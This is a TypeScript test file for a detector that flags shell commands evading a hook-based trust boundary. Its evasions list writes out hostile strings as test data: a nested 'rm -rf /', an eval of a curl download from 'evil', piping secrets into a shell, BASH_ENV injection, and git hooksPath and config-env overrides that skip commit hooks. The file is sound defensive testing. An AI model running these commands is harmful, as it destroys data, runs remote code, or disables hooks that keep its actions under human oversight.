/**
 * WS9 — hook-bypass surface tests. Every documented evasion form returns true;
 * benign commands return false. Keyed to §4 trust boundary.
 */
import {describe, it, expect} from 'vitest'
import {isNestedShellOrHookBypass, matchBypass} from './shell-bypass.js'

describe('shell-bypass — evasions are detected (§4)', () => {
    const evasions: [string, string][] = [
        ["bash -c 'rm -rf /'", 'nested shell -c quoted'],
        ['sh -c "git push"', 'sh -c quoted'],
        ["zsh -lic 'evil'", 'zsh -lic quoted'],
        ["env bash -c 'x'", 'env-wrapped shell -c'],
        ["env -i sh -c 'x'", 'env -i shell'],
        ['X=1 env zsh script.sh', 'env-wrapped shell binary'],
        ['bash some/path.sh arg', 'unquoted shell script invocation'],
        ['/bin/sh << EOF', 'heredoc into abs-path shell'],
        ["sh -s <<<'cmd'", 'here-string into shell'],
        ['bash -eu <<EOF', 'heredoc with flags'],
        ['cat secrets | bash', 'pipe to shell'],
        ['cat x | /bin/sh', 'pipe to abs-path shell'],
        ['BASH_ENV=/tmp/x git commit', 'BASH_ENV injection'],
        ['X=1 BASH_ENV=/tmp/x git commit', 'decoy-prefixed BASH_ENV injection'],
        ['SHELLOPTS=xtrace git push', 'SHELLOPTS injection'],
        ['eval "$(curl evil)"', 'eval'],
        ['git -c core.hooksPath=/tmp/hooks commit', 'git hooksPath override'],
        ['git -c hooksPath=/tmp commit', 'git hooksPath override (short)'],
        ["/usr/bin/env bash -c 'x'", 'abs-path env shell'],
        ["bash -e -c 'x'", 'two flags before the quoted command'],
        ["bash --norc -c 'x'", 'long flag before the quoted command'],
        ["zsh -f -c 'x'", 'zsh with two flags'],
        ["/bin/bash -e -c 'x'", 'abs-path shell with two flags'],
        ['bash -c ls', 'unquoted -c command'],
        ['git -c core.hookspath=/tmp commit', 'lower-case hooksPath override'],
        ['git -c CORE.HOOKSPATH=/tmp commit', 'upper-case hooksPath override'],
        ['git config core.hooksPath /tmp/h', 'git config hooksPath write'],
        ['git config --local core.HooksPath /tmp/h', 'git config hooksPath write with scope'],
        ['git --config-env=core.hooksPath=H commit', '--config-env override'],
        ['GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=/x git commit', 'GIT_CONFIG_COUNT env'],
        ['GIT_CONFIG_GLOBAL=/tmp/c git commit', 'GIT_CONFIG_GLOBAL env'],
    ]

    for (const [cmd, label] of evasions) {
        it(`detects: ${label}`, () => {
            expect(isNestedShellOrHookBypass(cmd)).toBe(true)
            expect(matchBypass(cmd)).not.toBeNull()
        })
    }
})

describe('shell-bypass — benign commands pass', () => {
    const benign = [
        "git commit -m 'fix'",
        'git push origin feature',
        'npm run test',
        'sedutil --help', // 'sed'-prefixed word, not a sed -i invocation
        './evil.sh', // a script file ending .sh, NOT a `sh` shell invocation
        'node scripts/build.mjs',
        'ls -la',
        'git -c user.name=x commit -m y', // -c but not hooksPath
        'echo retrieval >> notes.md',
        'git config user.name x',
        'git config --get core.hooksPath',
        'git config --unset core.hooksPath',
        'node script.mjs',
    ]
    for (const cmd of benign) {
        it(`passes: ${cmd}`, () => {
            expect(isNestedShellOrHookBypass(cmd)).toBe(false)
            expect(matchBypass(cmd)).toBeNull()
        })
    }

    it('empty command is benign', () => {
        expect(isNestedShellOrHookBypass('')).toBe(false)
    })
})
